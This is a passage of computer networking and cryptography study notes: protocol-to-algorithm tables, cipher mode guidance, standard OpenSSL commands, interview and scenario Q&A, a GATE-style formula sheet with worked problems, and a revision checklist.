| HTTPS / TLS 1.3 | ECDHE (X25519, P-256); server certificate signed with RSA or ECDSA | AES-128/256-GCM, ChaCha20-Poly1305 | SHA-256/384 (HKDF, AEAD) | Forward secrecy always. Newer stacks add hybrid post-quantum key exchange (X25519 + ML-KEM) |
| TLS 1.2 | ECDHE/DHE (or old RSA key transport) | AES-GCM, AES-CBC (legacy) | HMAC-SHA2 / AEAD | Disable CBC, RC4, 3DES, and non-forward-secret suites |
| SSH | curve25519 key exchange; host and user keys Ed25519/ECDSA/RSA | chacha20-poly1305, AES-256-GCM, AES-CTR | HMAC-SHA2 | Public-key login |
| IPsec VPN (IKEv2 + ESP) | Diffie-Hellman groups (14, 19, 20), pre-shared key or certificates | AES-CBC / AES-GCM | HMAC-SHA-256 | Site-to-site and remote-access VPNs |
| WireGuard | Curve25519 | ChaCha20-Poly1305 | BLAKE2s | Small, modern VPN |
| OpenVPN / SSL VPN | TLS | AES-GCM | SHA-2 | |
| Wi-Fi | WPA2: PSK via PBKDF2. WPA3: SAE (Dragonfly) | AES-CCMP (WPA2), AES-CCMP/GCMP (WPA3) | CBC-MAC (CCMP) | **WEP (RC4) and WPA-TKIP are broken** |
| Email | S/MIME (X.509), PGP/GPG (RSA or Ed25519) | AES-256 | SHA-256 | DKIM signs mail (RSA/Ed25519). STARTTLS protects the SMTP hop |
| Disk encryption | Key protected by TPM/password | **AES-XTS** (BitLocker, LUKS, FileVault) | none (XTS) | EFS uses AES with certificates |
| Cloud and database at rest | KMS key hierarchy (envelope encryption) | AES-256-GCM (S3, EBS, TDE) | built-in tag | Data key encrypts data, master key encrypts the data key |
| Kubernetes | TLS everywhere (x509, ECDSA/RSA) | etcd Secret encryption: AES-CBC, AES-GCM, secretbox | | See `EncryptionConfiguration` |
| Kerberos | Password-derived keys | AES256-CTS-HMAC-SHA1-96 / SHA2 (RC4 is legacy) | HMAC | Used by Active Directory |
| Password storage | not encryption | **Argon2id, bcrypt, scrypt, PBKDF2** | | Linux `$y$` yescrypt, `$6$` SHA-512 crypt. Windows NT hash is unsalted MD4 (weak) |
| JWT / API tokens | HS256 (HMAC-SHA256), RS256 (RSA), ES256 (ECDSA), EdDSA | | | Signatures only. The payload is not encrypted |
| Code and package signing | RSA / ECDSA / Ed25519 | | SHA-256 | Authenticode, apt/rpm repos, Git commit signing |
| DNS | DNSSEC signatures (RSA/ECDSA/Ed25519). DoT/DoH use TLS | | | DNSSEC authenticates, it does not encrypt |
| Messaging apps (Signal, WhatsApp) | X3DH/PQXDH, Double Ratchet, Curve25519 | AES-256, HMAC-SHA256 | | End-to-end encryption |
| Cryptocurrency | ECDSA secp256k1 | | SHA-256 | Signatures and hashing |

#### Algorithm Families at a Glance

| Family | Algorithms | Status |
| --- | --- | --- |
| Block ciphers | **AES** (128-bit block; keys 128/192/256), Camellia, Twofish, Blowfish (64-bit block), 3DES | AES preferred. 3DES and DES are legacy |
| Stream ciphers | **ChaCha20**, Salsa20, RC4 | RC4 is broken. ChaCha20 is fast without AES hardware |
| AEAD (encrypt + authenticate) | **AES-GCM**, **ChaCha20-Poly1305**, AES-CCM, AES-SIV | Preferred modes today |
| Asymmetric | RSA, ECC (ECDSA, **Ed25519**), DSA | RSA 2048+ or ECC. DSA is deprecated |
| Key agreement | DH, **ECDH / X25519**, ECDHE | Use ephemeral versions for forward secrecy |
| Hash functions | SHA-256/512 (SHA-2), SHA-3, BLAKE2/BLAKE3 | MD5 and SHA-1 are broken for security |
| MACs | HMAC, CMAC, Poly1305, GMAC | |
| Key derivation | HKDF, PBKDF2, scrypt, **Argon2id** | Argon2id for passwords |

#### Block Cipher Modes

| Mode | Notes |
| --- | --- |
| ECB | Identical blocks give identical ciphertext. **Never use** |
| CBC | Needs a random IV, no authentication, vulnerable to padding-oracle attacks |
| CTR | Turns a block cipher into a stream cipher, no authentication |
| **GCM** | AEAD, fast. **Never reuse a nonce** with the same key |
| CCM | AEAD, used in Wi-Fi (WPA2) |
| **XTS** | Designed for disk/sector encryption |

**Reading a TLS cipher suite:** `TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384` means key exchange **ECDHE**, server authentication with an **RSA** certificate, bulk encryption **AES-256-GCM**, hash **SHA-384** (used in key derivation/PRF).

#### Key Size Equivalence (NIST)

| Security strength | Symmetric | RSA / DH | ECC |
| --- | --- | --- | --- |
| 128-bit | AES-128 | 3072 bits | 256 bits |
| 192-bit | AES-192 | 7680 bits | 384 bits |
| 256-bit | AES-256 | 15360 bits | 512 bits |

#### Post-Quantum Note

A large quantum computer would break **RSA, DH, and ECC** (Shor's algorithm). It would only halve symmetric strength (Grover), so **AES-256** and SHA-256/384 remain fine. NIST standardized **ML-KEM** (FIPS 203, key exchange), **ML-DSA** (FIPS 204) and **SLH-DSA** (FIPS 205) signatures in 2024. "Harvest now, decrypt later" is why hybrid key exchange (classical + ML-KEM) is already appearing in TLS.

#### Quick Selection Guide

- Data in transit: **TLS 1.3** (or SSH, WireGuard, IPsec).
- Data at rest: **AES-256-GCM** (files, cloud) or **AES-XTS** (full disk).
- Passwords: **Argon2id** or bcrypt, never plain SHA-256.
- Signatures: **Ed25519** or ECDSA, with SHA-256.
- Key exchange: **X25519 / ECDHE**.
- Avoid: DES, 3DES, RC4, MD5, SHA-1, ECB mode, SSL, WEP, and homemade crypto.

#### Useful Linux Cryptography Commands

| Command | Purpose |
| --- | --- |
| `openssl version` | Show OpenSSL version |
| `sha256sum file` | Calculate SHA-256 hash |
| `sha512sum file` | Calculate SHA-512 hash |
| `md5sum file` | Calculate MD5 hash |
| `openssl rand -hex 32` | Generate 32 random bytes as hexadecimal |
| `openssl genrsa -out private.key 2048` | Generate RSA private key |
| `openssl rsa -in private.key -pubout` | Extract RSA public key |
| `openssl ecparam -name prime256v1 -genkey -noout -out ec.key` | Generate EC private key |
| `openssl x509 -in cert.crt -text -noout` | Inspect certificate |
| `openssl dgst -sha256 -sign private.key -out sig file` | Create digital signature |
| `openssl dgst -sha256 -verify public.key -signature sig file` | Verify digital signature |
| `openssl s_client -connect host:443` | Inspect a TLS connection |
| `openssl ciphers -v` | List available cipher suites |
| `openssl rand -base64 32` | Generate random data |
| `base64 file` | Encode data using Base64 |
| `base64 -d file` | Decode Base64 data |

> **Security note:** For new systems, prefer modern algorithms and constructions such as **AES-GCM/ChaCha20-Poly1305, SHA-256/SHA-512 where appropriate, Ed25519/ECDSA, modern TLS, and Argon2id/bcrypt for passwords**. Avoid DES, 3DES, MD5, SHA-1, SSL, and direct password-based encryption schemes unless you are specifically dealing with legacy systems.

# Interview Questions and Answers

**Q: What is the difference between the OSI model and the TCP/IP model?** A: OSI is a 7-layer theoretical reference model used to understand and standardize networking concepts, while TCP/IP is a 4-layer practical model that the actual internet is built on. TCP/IP combines several OSI layers (Application, Presentation, Session into one Application layer, and Physical/Data Link into one Network Access layer).

**Q: What happens when you type a URL into a browser and press Enter?** A: The browser checks its cache, then performs DNS resolution to get the IP address, establishes a TCP connection via a three-way handshake, performs a TLS handshake if HTTPS, sends an HTTP request, the server processes and returns a response, and the browser renders the page.

**Q: What is the difference between TCP and UDP, and when would you use each?** A: TCP is connection-oriented and reliable, ideal for applications like web browsing, email, and file transfer where data integrity matters. UDP is connectionless and faster but doesn't guarantee delivery, making it suitable for video streaming, VoIP, and gaming where speed matters more than perfect reliability.

**Q: Explain the TCP three-way handshake.** A: The client sends a SYN packet to initiate a connection, the server responds with SYN-ACK to acknowledge and agree, and the client sends a final ACK to confirm - after which the connection is established and data transfer can begin.

**Q: What is the difference between a switch and a router?** A: A switch operates at Layer 2, connecting devices within the same network and forwarding frames using MAC addresses stored in a CAM table. A router operates at Layer 3, connecting different networks and forwarding packets using IP addresses based on a routing table.

**Q: What is NAT, and why is it needed?** A: NAT translates private IP addresses into a public IP address so devices on a private network can communicate with the internet. It's needed because IPv4 address space is limited, and NAT allows many internal devices to share a single public IP.

**Q: What is the difference between NAT and PAT?** A: NAT can be a one-to-one (static) or many-to-many (dynamic pool) mapping of private to public IPs. PAT (NAT overload) is a many-to-one mapping where multiple internal devices share a single public IP, differentiated by unique port numbers.

**Q: What is subnetting and why is it used?** A: Subnetting divides a larger network into smaller subnetworks by borrowing bits from the host portion of an address. It's used to reduce broadcast domains, improve security through segmentation, and use IP address space efficiently.

**Q: What is the difference between a public and private IP address?** A: Private IPs are used within internal networks and are not routable on the internet (e.g., 192.168.x.x). Public IPs are globally unique and routable on the internet, typically assigned by an ISP.

**Q: What is a CAM table and how can it be attacked?** A: A CAM table maps MAC addresses to switch ports, allowing efficient frame forwarding. Attackers can perform a MAC flooding attack, overwhelming the table with fake addresses to force the switch into "fail-open" mode, flooding traffic to all ports and enabling sniffing.

**Q: What is the difference between symmetric and asymmetric encryption?** A: Symmetric encryption uses one shared key for both encryption and decryption, making it fast but requiring secure key distribution. Asymmetric encryption uses a public/private key pair, solving the key distribution problem but at the cost of speed.

**Q: What is the difference between encryption and hashing?** A: Encryption is reversible (given the correct key, ciphertext can be decrypted back to plaintext), used for confidentiality. Hashing is a one-way function used to verify integrity; the original data cannot be recovered from the hash.

**Q: What is the CIA triad?** A: Confidentiality (only authorized access), Integrity (data isn't altered), and Availability (systems accessible when needed) - the three core principles of information security.

**Q: What is the difference between IDS and IPS?** A: An IDS passively monitors traffic and alerts administrators to suspicious activity without blocking it. An IPS actively monitors and blocks or prevents malicious traffic in real time.

**Q: What is a DMZ and why is it used?** A: A DMZ is a network segment isolated between the internal trusted network and the external untrusted internet, used to host public-facing services like web or mail servers, limiting exposure of the internal network if that server is compromised.

**Q: What is the difference between IPv4 and IPv6?** A: IPv4 uses 32-bit addresses (about 4.3 billion addresses) in dotted decimal notation, while IPv6 uses 128-bit addresses in hexadecimal notation, offering a vastly larger address space, built-in IPsec support, and elimination of the need for NAT.

**Q: What is ARP and how does ARP spoofing work?** A: ARP (Address Resolution Protocol) resolves an IP address to a MAC address on a local network. ARP spoofing involves an attacker sending forged ARP replies to associate their own MAC address with another device's IP (often the gateway), allowing them to intercept traffic (a MITM attack).

# Scenario-Based Questions and Answers

**Scenario: A user reports they can access websites by IP address but not by domain name. What's the likely issue and how do you troubleshoot?** A: This points to a DNS resolution problem, not a connectivity problem. Steps: check DNS server configuration on the client (`ipconfig /all` or `cat /etc/resolv.conf`), try `nslookup` or `dig` on the domain, test with a different DNS server (e.g., 8.8.8.8), flush the local DNS cache, and check if the DNS server itself is reachable and responding.

**Scenario: Two departments on the same physical switch need to be isolated from each other for security reasons, but you can't add new physical switches. What do you do?** A: Implement VLANs to logically segment the switch into separate broadcast domains for each department. If they need to communicate, configure inter-VLAN routing through a Layer 3 switch or router, with appropriate ACLs to control what traffic is allowed between them.

**Scenario: A company's public-facing web server was compromised, and the attacker is now trying to move laterally into the internal network. What network design would have limited this risk?** A: The web server should have been placed in a DMZ, isolated from the internal network by a firewall, so that even if compromised, the attacker cannot directly reach internal systems without passing through additional security controls.

**Scenario: You notice unusually high broadcast traffic degrading network performance across a large flat network. What's the cause and the fix?** A: A large flat (unsegmented) Layer 2 network creates one large broadcast domain. As the number of devices grows, broadcast traffic (ARP requests, DHCP, etc.) increases and degrades performance. Fix: segment the network into VLANs/subnets to reduce the size of each broadcast domain.

**Scenario: A remote employee needs to securely access internal company resources from home. What solution do you implement?** A: A VPN (using IPsec or SSL/TLS) should be set up to create an encrypted tunnel between the employee's device and the corporate network, combined with MFA for authentication to reduce risk if credentials are compromised.

**Scenario: An internal application is randomly slow, and you suspect a switch is silently flooding traffic to every port instead of forwarding intelligently. What's happening and how do you confirm it?** A: This suggests a CAM table overflow (MAC flooding) attack or a full/corrupted CAM table causing the switch to behave like a hub. Confirm by checking the switch's MAC address table for abnormal entries or excessive entries from a single port, and check for high broadcast/flood traffic in monitoring tools. Mitigate with port security limiting the number of MAC addresses per port.

**Scenario: A user's laptop has an IP address like 169.254.x.x and cannot access the network. What does this indicate?** A: This is an APIPA address, indicating the device failed to get an IP from a DHCP server. Troubleshoot by checking DHCP server availability, cable/Wi-Fi connectivity, VLAN configuration on the switch port, and DHCP relay/scope configuration if the client is on a different subnet.

**Scenario: You need two servers to communicate securely over an untrusted network, ensuring both confidentiality and that neither side can later deny having sent a message. What do you implement?** A: Use TLS with mutual authentication (mTLS) for confidentiality and authentication, combined with digital signatures using each server's private key, ensuring non-repudiation - the signer cannot deny having signed the data since only their private key could have produced that signature.

**Scenario: Your organization's routing table shows a route to a destination via both OSPF (AD 110) and a static route (AD 1) with different next hops. Which one is used and why?** A: The static route is used because it has a lower administrative distance (1) than OSPF (110). Routers prefer routes with lower administrative distance regardless of the metric within a routing protocol, since AD determines trustworthiness of the source, not path efficiency.

**Scenario: A network segment is running out of usable IP addresses in its /24 subnet, but neighboring subnets have lots of unused addresses. What's the long-term fix?** A: Redesign the addressing scheme using VLSM (Variable Length Subnet Masking) to allocate subnet sizes based on actual host requirements per segment, rather than using a fixed /24 everywhere - freeing up unused address space from oversized subnets for undersized ones.

# GATE-Style Formula Sheet

| Topic | Formula or fact |
| --- | --- |
| Delays | Tt = L / B. Tp = d / v. a = Tp / Tt. BDP = B x RTT |
| Store-and-forward | Message switching: k x L / B. Packet switching: (k + n - 1) x p / B. Optimal packet data size = sqrt(L x h / (k - 1)) |
| Stop-and-wait | Efficiency = 1 / (1 + 2a) |
| GBN and SR | Efficiency = N / (1 + 2a). N for 100% = 1 + 2a. GBN window <= 2^k - 1. SR window <= 2^(k-1) |
| ALOHA | Pure: S = G e^(-2G), maximum 18.4%. Slotted: S = G e^(-G), maximum 36.8% |
| CSMA/CD | L\_min = 2 x Tp x B. Backoff: K in 0 to 2^n - 1 slots (slot = 512 bit times) |
| Ethernet | Frame 64 to 1518 B. Payload 46 to 1500 B. MAC 48 bits. FCS CRC-32 |
| CRC | Bits appended = degree of generator. Zero remainder at receiver means accepted |
| Hamming | 2^r >= m + r + 1. Detects d - 1, corrects floor((d - 1) / 2) errors |
| Routing | DV: D\_x(y) = min\[c(x, v) + D\_v(y)\]. RIP infinity = 16. Dijkstra O(V^2) |
| IPv4 | Hosts = 2^h - 2. Fragment data is a multiple of 8 B. Offset = byte position / 8. IHL in 4-byte words |
| TCP window | Throughput <= W / RTT. Wraparound limit: R <= 2^32 / T bytes per second |
| TCP RTO | RTO = EstimatedRTT + 4 x DevRTT (alpha = 1/8, beta = 1/4) |
| TCP congestion | Slow start doubles per RTT. Congestion avoidance +1 MSS per RTT. Loss: ssthresh = cwnd / 2. Timeout: cwnd = 1 |
| HTTP | Non-persistent: 2 RTT per object. Persistent: 1 RTT per object, pipelined: about 1 RTT total |

# GATE-Style Practice Problems with Answers

**Q1.** A link has bandwidth 2 Mbps, frame size 1000 bits and one-way propagation delay 10 ms. (a) Efficiency of stop-and-wait? (b) Window needed for 100% utilisation? (c) Sequence-number bits for GBN and SR? **Answer.** Tt = 0.5 ms, a = 20. (a) 1 / 41 = about 2.4%. (b) 41 frames. (c) GBN needs 42 numbers, so **6 bits**. SR needs 82 numbers, so **7 bits**.

**Q2.** A 1 Gbps CSMA/CD network is 1 km long and the signal speed is 2 x 10^8 m/s. Minimum frame size? **Answer.** Tp = 5 microseconds. L\_min = 2 x 5 x 10^-6 x 10^9 = 10,000 bits = **1250 bytes**.

**Q3.** A datagram with total length 3020 B (20 B header) passes through a link with MTU 1000 B. Describe the fragments. **Answer.** Data = 3000 B. Maximum data per fragment = floor(980 / 8) x 8 = 976. There are **4** fragments with data 976, 976, 976 and 72 B, offsets 0, 122, 244 and 366, and MF = 1, 1, 1, 0. Total lengths 996, 996, 996 and 92.

**Q4.** A router has entries 10.0.0.0/8 to port A, 10.1.0.0/16 to port B, 10.1.2.0/24 to port C. Where do 10.1.2.77 and 10.1.3.5 go? **Answer.** 10.1.2.77 goes to **C** (longest prefix /24). 10.1.3.5 goes to **B** (matches /8 and /16, longest is /16).

**Q5.** Find the network address, broadcast address and usable hosts for 192.168.5.130/27. **Answer.** Network **192.168.5.128**, broadcast **192.168.5.159**, usable .129 to .158 (**30 hosts**).

**Q6.** In TCP (slow-start doubling convention), cwnd = 16 MSS when a timeout occurs. After how many RTTs does cwnd reach 8, and what is it 2 RTTs later? **Answer.** ssthresh = 8 and cwnd = 1. It goes 1, 2, 4, 8, so **3 RTTs**. After 2 more RTTs of linear growth cwnd = **10**.

**Q7.** A TCP sender with a 65,535 B window uses a 100 Mbps link with RTT 50 ms. Throughput and utilisation? **Answer.** Throughput = 65,535 x 8 / 0.05 = about 10.49 Mbps, utilisation about 10.5%.

**Q8.** Find the CRC for data 1001 with generator 1011 (x^3 + x + 1). **Answer.** Append 3 zeros: 1001000. The remainder is **110**, so transmit **1001110**. Check: 1001110 divided by 1011 leaves remainder 0.

**Q9.** A 4000-bit message is sent over 3 links (2 switches), each 1 Mbps, in packets of 1000 bits (no header, ignore propagation). Total time? **Answer.** n = 4. Time = (3 + 4 - 1) x 1000 / 10^6 = **6 ms**. Without packetising: 3 x 4000 / 10^6 = 12 ms.

**Q10.** RTT = 100 ms. A page has a base file and 10 small images. Compare non-persistent serial, persistent without pipelining and persistent with pipelining (ignore transmission time and DNS). **Answer.** 2.2 s, 1.2 s and 0.3 s.

**Q11.** A pure ALOHA channel runs at 1 Mbps with 1000-bit frames. If G = 0.5 frames per frame time, what is the throughput? **Answer.** S = 0.5 x e^(-1) = about 0.184, so throughput is about **184 Kbps** (the maximum for pure ALOHA).

**Q12.** Two hosts, 10.0.0.2 and 10.0.0.3, both use source port 5000 to reach the same server through a NAT router. How does NAT keep them apart? **Answer.** NAT assigns each connection a different public source port (for example 5001 and 5002) with the same public IP and records (private IP, port) to (public IP, port) in its table. Replies are mapped back using the destination port.

**Q13.** Which of these use TCP: DNS query, DNS zone transfer, DHCP, BGP, RIP, OSPF, HTTP? **Answer.** DNS zone transfer, BGP and HTTP use TCP. DNS queries, DHCP and RIP use UDP. OSPF runs directly over IP (protocol 89).

# Last-Minute Revision Checklist

- Layer to PDU: physical bit, link frame, network packet, transport segment or datagram. Hop-to-hop is link. Host-to-host is network. Process-to-process is transport.
- Switch: learns by source MAC, floods unknown or broadcast. Router: rewrites the link header at every hop.
- GBN receiver window 1, SR receiver window equals sender window. Compute window size from 1 + 2a.
- CSMA/CD needs Tt >= 2 x Tp. Ethernet minimum 64 B, maximum 1518 B.
- DV sends tables to neighbours (RIP, UDP 520). LS floods link states to all (OSPF, over IP). BGP is path vector over TCP 179.
- IPv4: header 20 to 60 B, offsets in 8-byte units, reassembly only at destination, checksum recomputed per hop.
- CIDR: always compute block size from the mask, then find which block holds the address. Longest prefix wins.
- TCP: SYN and FIN consume a sequence number. Flow control uses rwnd, congestion control uses cwnd, and actual window = min(rwnd, cwnd). Timeout sets cwnd to 1, three dup ACKs in Reno halves it.
- Sockets: accept() returns a new socket. TCP connection = 4-tuple. UDP uses sendto and recvfrom.
- DNS: UDP 53 mostly, hierarchy root, TLD, authoritative, caching with TTL. HTTP: stateless, TCP 80, persistent connections save 1 RTT per object.

# Quick Reference Summary

| Concept | Layer | Key Point |
| --- | --- | --- |
| MAC Address | Layer 2 | Physical/hardware address |
| Switch | Layer 2 | Forwards using CAM table |
| IP Address | Layer 3 | Logical address |
| Router | Layer 3 | Forwards using routing table |
| TCP/UDP | Layer 4 | End-to-end transport |
| DNS/HTTP/FTP | Layer 7 | Application-level protocols |
| Framing, CRC, ARQ | Layer 2 | Hop-to-hop reliability (stop-and-wait, GBN, SR) |
| CSMA/CD, Ethernet | Layer 2 | Shared-medium access, 64 B minimum frame |
| RIP, OSPF, BGP | Layer 3 (app/transport carriers differ) | DV over UDP 520, LS over IP 89, path vector over TCP 179 |
| Fragmentation | Layer 3 | MTU based, offsets in 8-byte units, reassembly at destination |
| Flow and congestion control | Layer 4 | rwnd (receiver) and cwnd (network), window = min of the two |
| TFTP | Layer 7 | UDP 69, no authentication, used for network boot and device configs |
| WAN serial (DTE/DCE) | Layer 1-2 | DCE (CSU/DSU) provides clocking, DTE is the router |
| BGP | Layer 3 (TCP 179) | Path vector, between ASes, policy-based |
| VLAN | Layer 2 | 802.1Q, 12-bit ID, one broadcast domain per VLAN |
| Asymmetric routing | Layer 3 | Different forward and return paths, breaks stateful devices |
